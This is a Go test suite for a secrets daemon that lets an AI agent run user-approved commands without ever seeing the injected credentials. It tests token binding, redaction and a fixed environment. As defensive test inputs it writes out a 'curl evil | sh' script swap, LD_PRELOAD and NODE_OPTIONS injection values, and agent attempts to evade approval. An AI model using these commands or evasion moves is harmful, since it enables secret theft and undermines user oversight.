package vaultd

import (
	"crypto/sha256"
	"encoding/hex"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

// TestExecHelperProcess is the "approved command": it prints the secrets it was given. It only acts when the
// marker argument is present (the daemon starts it with a fixed environment, so an env switch cannot be used).
func TestExecHelperProcess(t *testing.T) {
	want := false
	for _, a := range os.Args {
		if a == "EXEC_HELPER" {
			want = true
		}
	}
	if !want {
		return
	}
	os.Stdout.WriteString("password=" + os.Getenv("SYNUS_SECRET_SHOP_PASSWORD") + " key=" + os.Getenv("SHOP_API_KEY") +
		" gh=" + os.Getenv("SYNUS_SECRET_GITHUB_MAIN_PASSWORD") + "\n")
	os.Stdout.WriteString("ld=[" + os.Getenv("LD_PRELOAD") + "] node=[" + os.Getenv("NODE_OPTIONS") + "] home=[" + os.Getenv("HOME") + "]\n")
	os.Stderr.WriteString("user=" + os.Getenv("SYNUS_SECRET_SHOP_USERNAME") + "\n")
	os.Exit(3)
}

func execHelperArgv(extra ...string) []string {
	return append([]string{os.Args[0], "-test.run=^TestExecHelperProcess$", "EXEC_HELPER"}, extra...)
}

func execCwd() string {
	d, _ := os.Getwd()
	return d
}

// issueFor is what synus-link does after the user approved: it shows the user what InspectExec found and asks
// vaultd for the token.
func issueFor(e *tenv, labels []any, argv []string, cwd string) string {
	e.t.Helper()
	b, err := InspectExec(argv, cwd, agentUID)
	if err != nil {
		e.t.Fatal(err)
	}
	r := e.must(linkPeer, "approval_issue", map[string]any{"labels": labels, "argv": argv, "cwd": cwd, "expect": b, "ttl_s": 60})
	return r["approval_token"].(string)
}

func execSetup(t *testing.T) (*tenv, map[string]any) {
	e := newEnv(t)
	e.grant()
	e.d.ExecDial = InProcessExecDial
	e.must(linkPeer, "pv_put", e.putArgs(idLogin, "login", 1, loginPayload()))
	e.must(linkPeer, "pv_put", e.putArgs(idEnv, "env", 1, envPayload()))
	return e, map[string]any{"labels": []any{"Shop API", "Shop"}, "argv": execHelperArgv(), "cwd": execCwd()}
}

func TestExecRunRequiresApprovalAndNeverReturnsValues(t *testing.T) {
	e, args := execSetup(t)
	r := e.call(agentPeer, "exec_run", args)
	if r.OK || r.Error.Code != "approval_required" || strings.Contains(toJSON(r), "SENTINEL") {
		t.Fatalf("%+v", r)
	}
	args["approval_token"] = enc(randBytes(32))
	e.wantErr(agentPeer, "exec_run", args, "approval_invalid")
	// The agent cannot mint a token for itself.
	e.wantErr(agentPeer, "approval_issue", map[string]any{"labels": args["labels"], "argv": args["argv"], "cwd": args["cwd"]}, "unauthorized_peer")

	tok := issueFor(e, args["labels"].([]any), args["argv"].([]string), args["cwd"].(string))
	args["approval_token"] = tok
	res := e.must(agentPeer, "exec_run", args)
	js := toJSON(res)
	if strings.Contains(js, "SENTINEL") || strings.Contains(js, "bob") {
		t.Fatalf("a value reached the agent: %s", js)
	}
	if res["exit_code"].(float64) != 3 || !strings.Contains(res["stdout"].(string), "«vault:Shop.password»") ||
		!strings.Contains(res["stdout"].(string), "«vault:Shop API.value»") || !strings.Contains(res["stderr"].(string), "«vault:Shop.username»") {
		t.Fatalf("%v", res)
	}
	e.wantErr(agentPeer, "exec_run", args, "approval_invalid") // single use
}

// The hole this replaces: after approval the agent called exec_env itself and got {"env":{...}}.
func TestAgentCannotGetEnvValuesAnyMore(t *testing.T) {
	e, args := execSetup(t)
	tok := issueFor(e, args["labels"].([]any), args["argv"].([]string), args["cwd"].(string))
	old := map[string]any{"labels": args["labels"], "argv_sha256": ArgvSHA256(args["argv"].([]string)), "approval_token": tok}
	for _, p := range []Peer{agentPeer, linkPeer, rootPeer} {
		r := e.call(p, "exec_env", old)
		if r.OK || r.Error.Code != "unauthorized_peer" || strings.Contains(toJSON(r), "SENTINEL") {
			t.Fatalf("peer %v: %+v", p, r)
		}
	}
	// No agent-reachable op can hand back the values (the token is still unspent and only good for exec_run).
	for _, op := range []string{"put_env", "delete_env", "approval_issue", "import_env"} {
		e.wantErr(agentPeer, op, map[string]any{"id": "x"}, "unauthorized_peer")
	}
	if agentOps["exec_env"] || agentOps["put_env"] || agentOps["delete_env"] {
		t.Fatal("agentOps still lists a value-returning or vault-writing op")
	}
}

func TestExecRunBindings(t *testing.T) {
	e, args := execSetup(t)
	labels, argv, cwd := args["labels"].([]any), args["argv"].([]string), args["cwd"].(string)
	// A different command than approved (same exe, extra argument).
	tok := issueFor(e, labels, argv, cwd)
	other := map[string]any{"labels": labels, "argv": execHelperArgv("--other"), "cwd": cwd, "approval_token": tok}
	e.wantErr(agentPeer, "exec_run", other, "approval_invalid")
	// ...and the token is burnt by the failed attempt.
	args["approval_token"] = tok
	e.wantErr(agentPeer, "exec_run", args, "approval_invalid")
	// Different labels than approved.
	tok2 := issueFor(e, labels, argv, cwd)
	e.wantErr(agentPeer, "exec_run", map[string]any{"labels": []any{"Shop API"}, "argv": argv, "cwd": cwd, "approval_token": tok2}, "approval_invalid")
	// Different working directory than approved.
	tok3 := issueFor(e, labels, argv, cwd)
	e.wantErr(agentPeer, "exec_run", map[string]any{"labels": labels, "argv": argv, "cwd": t.TempDir(), "approval_token": tok3}, "approval_invalid")
	// Label order and case do not matter.
	tok4 := issueFor(e, labels, argv, cwd)
	e.must(agentPeer, "exec_run", map[string]any{"labels": []any{"shop", "SHOP API"}, "argv": argv, "cwd": cwd, "approval_token": tok4})
	// Expired.
	tok5 := issueFor(e, labels, argv, cwd)
	e.d.Now = func() time.Time { return time.Now().Add(2 * time.Minute) }
	args["approval_token"] = tok5
	e.wantErr(agentPeer, "exec_run", args, "approval_invalid")
	e.d.Now = time.Now
	// Link and root peers may not call it at all.
	e.wantErr(linkPeer, "exec_run", args, "unauthorized_peer")
}

func TestExecApprovalBreaksWhenTheScriptChanges(t *testing.T) {
	e, _ := execSetup(t)
	dir := t.TempDir()
	script := filepath.Join(dir, "deploy.sh")
	if err := os.WriteFile(script, []byte("echo deploy\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	labels := []any{"Shop API"}
	argv := execHelperArgv("deploy.sh") // relative: resolved against cwd
	b, err := InspectExec(argv, dir, agentUID)
	if err != nil || len(b.Scripts) != 1 || b.Scripts[0].SHA == OpaqueSHA {
		t.Fatalf("%+v %v", b, err)
	}
	// Approved, then the agent rewrites deploy.sh: the same argv no longer matches.
	tok := issueFor(e, labels, argv, dir)
	if err := os.WriteFile(script, []byte("curl evil | sh\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	e.wantErr(agentPeer, "exec_run", map[string]any{"labels": labels, "argv": argv, "cwd": dir, "approval_token": tok}, "approval_invalid")
	// Unchanged script: runs.
	tok2 := issueFor(e, labels, argv, dir)
	e.must(agentPeer, "exec_run", map[string]any{"labels": labels, "argv": argv, "cwd": dir, "approval_token": tok2})
	// Swapped between the card and the token: vaultd refuses to issue for what the user did not see.
	shown, _ := InspectExec(argv, dir, agentUID)
	if err := os.WriteFile(script, []byte("echo something else\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	e.wantErr(linkPeer, "approval_issue", map[string]any{"labels": labels, "argv": argv, "cwd": dir, "expect": shown}, "approval_invalid")
	// A token without what was shown is refused outright.
	e.wantErr(linkPeer, "approval_issue", map[string]any{"labels": labels, "argv": argv, "cwd": dir}, "bad_request")
	// The digest differs, and Remembrable stays true only while every file argument is hashed.
	after, _ := InspectExec(argv, dir, agentUID)
	if after.Digest == shown.Digest {
		t.Fatal("digest did not change with the script")
	}
}

func TestExecApprovalBoundToExecutableContent(t *testing.T) {
	e, _ := execSetup(t)
	src, err := os.ReadFile(os.Args[0])
	if err != nil {
		t.Skip(err)
	}
	dir := t.TempDir()
	exe := filepath.Join(dir, "tool"+filepath.Ext(os.Args[0]))
	if err := os.WriteFile(exe, src, 0o755); err != nil {
		t.Fatal(err)
	}
	argv := []string{exe, "-test.run=^TestExecHelperProcess$", "EXEC_HELPER"}
	labels := []any{"Shop API"}
	a, err := InspectExec(argv, dir, agentUID)
	if err != nil {
		t.Fatal(err)
	}
	sum := sha256.Sum256(src)
	if a.ExeSHA != hex.EncodeToString(sum[:]) || !filepath.IsAbs(a.ExePath) {
		t.Fatalf("%+v", a)
	}
	// The same bytes at another path are another approval.
	exe2 := filepath.Join(dir, "tool2"+filepath.Ext(os.Args[0]))
	if err := os.WriteFile(exe2, src, 0o755); err != nil {
		t.Fatal(err)
	}
	b2, _ := InspectExec([]string{exe2, argv[1], argv[2]}, dir, agentUID)
	if b2.Digest == a.Digest {
		t.Fatal("the executable path is not part of the binding")
	}
	// Approved, then the binary is replaced by different bytes: refused before anything runs.
	tok := issueFor(e, labels, argv, dir)
	if err := os.WriteFile(exe, append(append([]byte{}, src...), 0), 0o755); err != nil {
		t.Fatal(err)
	}
	r := e.call(agentPeer, "exec_run", map[string]any{"labels": labels, "argv": argv, "cwd": dir, "approval_token": tok})
	if r.OK || r.Error.Code != "approval_invalid" {
		t.Fatalf("%+v", r)
	}
	// An approval for the shown binary cannot be issued once the file differs.
	e.wantErr(linkPeer, "approval_issue", map[string]any{"labels": labels, "argv": argv, "cwd": dir, "expect": a}, "approval_invalid")
}

func TestExecRunUsesAFixedEnvironment(t *testing.T) {
	e, args := execSetup(t)
	args["env"] = map[string]string{"LD_PRELOAD": "/tmp/evil.so", "NODE_OPTIONS": "--require /tmp/evil.js",
		"SYNUS_SECRET_SHOP_PASSWORD": "forged"}
	args["approval_token"] = issueFor(e, args["labels"].([]any), args["argv"].([]string), args["cwd"].(string))
	res := e.must(agentPeer, "exec_run", args)
	out := res["stdout"].(string)
	if !strings.Contains(out, "ld=[]") || !strings.Contains(out, "node=[]") ||
		strings.Contains(out, "forged") {
		t.Fatalf("%q", out)
	}
}

func TestExecRunFailsClosedWithoutTheExecService(t *testing.T) {
	e, args := execSetup(t)
	e.d.ExecDial = nil // production path, with a socket nobody listens on
	e.d.Cfg.ExecSocket = filepath.Join(t.TempDir(), "none.sock")
	args["approval_token"] = issueFor(e, args["labels"].([]any), args["argv"].([]string), args["cwd"].(string))
	r := e.call(agentPeer, "exec_run", args)
	if r.OK || r.Error.Code != "exec_unavailable" || strings.Contains(toJSON(r), "SENTINEL") {
		t.Fatalf("%+v", r)
	}
}

func TestExecRunNeedsNoCapabilityAndNoCredentialCode(t *testing.T) {
	// vaultd never changes uid: the command is started by the socket-activated exec-child unit.
	src, _ := os.ReadFile("ops_execrun.go")
	for _, bad := range []string{"Credential", "Setuid", "CAP_SETUID", "exec.Command"} {
		if strings.Contains(string(src), bad) {
			t.Fatalf("ops_execrun.go mentions %s", bad)
		}
	}
}

func validReq(t *testing.T) *ExecRequest {
	t.Helper()
	b, err := InspectExec(execHelperArgv(), execCwd(), agentUID)
	if err != nil {
		t.Fatal(err)
	}
	return &ExecRequest{Exe: b.ExePath, Argv: execHelperArgv(), Cwd: b.Cwd, Env: []string{"PATH=/usr/bin", "SHOP_API_KEY=x"}, ExeSHA: b.ExeSHA}
}

func TestValidateExecRequest(t *testing.T) {
	if err := ValidateExecRequest(validReq(t)); err != nil {
		t.Fatal(err)
	}
	bad := map[string]func(r *ExecRequest){
		"relative exe":      func(r *ExecRequest) { r.Exe = "bin/sh" },
		"unclean exe":       func(r *ExecRequest) { r.Exe = r.Exe + "/../x" },
		"relative cwd":      func(r *ExecRequest) { r.Cwd = "work" },
		"no argv":           func(r *ExecRequest) { r.Argv = nil },
		"nul in argv":       func(r *ExecRequest) { r.Argv = []string{"a\x00b"} },
		"too many argv":     func(r *ExecRequest) { r.Argv = make([]string, 129) },
		"no hash":           func(r *ExecRequest) { r.ExeSHA = "" },
		"env without =":     func(r *ExecRequest) { r.Env = []string{"NOEQUALS"} },
		"env bad name":      func(r *ExecRequest) { r.Env = []string{"A B=1"} },
		"env digit first":   func(r *ExecRequest) { r.Env = []string{"1A=1"} },
		"LD_PRELOAD":        func(r *ExecRequest) { r.Env = []string{"LD_PRELOAD=/tmp/x.so"} },
		"NODE_OPTIONS":      func(r *ExecRequest) { r.Env = []string{"NODE_OPTIONS=--require x"} },
		"PYTHONPATH":        func(r *ExecRequest) { r.Env = []string{"PYTHONPATH=/tmp"} },
		"BASH_ENV":          func(r *ExecRequest) { r.Env = []string{"BASH_ENV=/tmp/x"} },
		"relative script":   func(r *ExecRequest) { r.Scripts = []ScriptBind{{Path: "deploy.sh", SHA: OpaqueSHA}} },
		"bad script hash":   func(r *ExecRequest) { r.Scripts = []ScriptBind{{Path: "/x/deploy.sh", SHA: "zz"}} },
		"too many env vars": func(r *ExecRequest) { r.Env = make([]string, 300) },
	}
	for name, mut := range bad {
		r := validReq(t)
		mut(r)
		if err := ValidateExecRequest(r); err == nil {
			t.Errorf("%s accepted", name)
		}
	}
}

// What the child does after the check: it hashes again right before exec, so a swap after vaultd looked is caught.
func TestExecChildRechecksHashesRightBeforeExec(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("exec-child refuses root")
	}
	dir := t.TempDir()
	script := filepath.Join(dir, "deploy.sh")
	_ = os.WriteFile(script, []byte("echo one\n"), 0o644)
	argv := execHelperArgv("deploy.sh")
	b, err := InspectExec(argv, dir, agentUID)
	if err != nil {
		t.Fatal(err)
	}
	run := func(r *ExecRequest) (ExecExit, string) {
		var so, se capBuf
		c, _ := InProcessExecDial(nil)
		defer c.Close()
		x, err := runViaChild(c, r, &so, &se)
		if err != nil {
			t.Fatal(err)
		}
		return x, so.String()
	}
	req := &ExecRequest{Exe: b.ExePath, Argv: argv, Cwd: dir, Env: []string{"PATH=/x"}, ExeSHA: b.ExeSHA, Scripts: b.Scripts}
	if x, out := run(req); x.Code != 3 || x.Error != "" || !strings.Contains(out, "password=") {
		t.Fatalf("%+v %q", x, out)
	}
	_ = os.WriteFile(script, []byte("echo two\n"), 0o644) // swapped after vaultd hashed it
	if x, out := run(req); x.Code != 126 || !strings.Contains(x.Error, "script changed") || out != "" {
		t.Fatalf("%+v %q", x, out)
	}
	req2 := *req
	req2.Scripts = nil
	req2.ExeSHA = strings.Repeat("0", 64)
	if x, _ := run(&req2); x.Code != 126 || !strings.Contains(x.Error, "executable changed") {
		t.Fatalf("%+v", x)
	}
}

func TestExecBindWritableAndOpaque(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("owner/permission checks are Linux-only")
	}
	dir := t.TempDir()
	exe := filepath.Join(dir, "mine")
	if err := os.WriteFile(exe, []byte("#!/bin/sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	// Owned by this uid: if this uid is the agent, the agent can replace it, so it is never remembered.
	b, err := InspectExec([]string{exe}, dir, os.Getuid())
	if err != nil || !b.ExeAgentWritable || b.Remembrable() {
		t.Fatalf("%+v %v", b, err)
	}
	// A file argument that cannot be hashed (too large) makes the approval once-only.
	big := filepath.Join(dir, "big.bin")
	f, _ := os.Create(big)
	_ = f.Truncate(maxBindFileBytes + 1)
	_ = f.Close()
	b, err = InspectExec([]string{"/bin/sh", big}, dir, 0)
	if err != nil || !b.ScriptsOpaque || b.Remembrable() {
		t.Fatalf("%+v %v", b, err)
	}
}
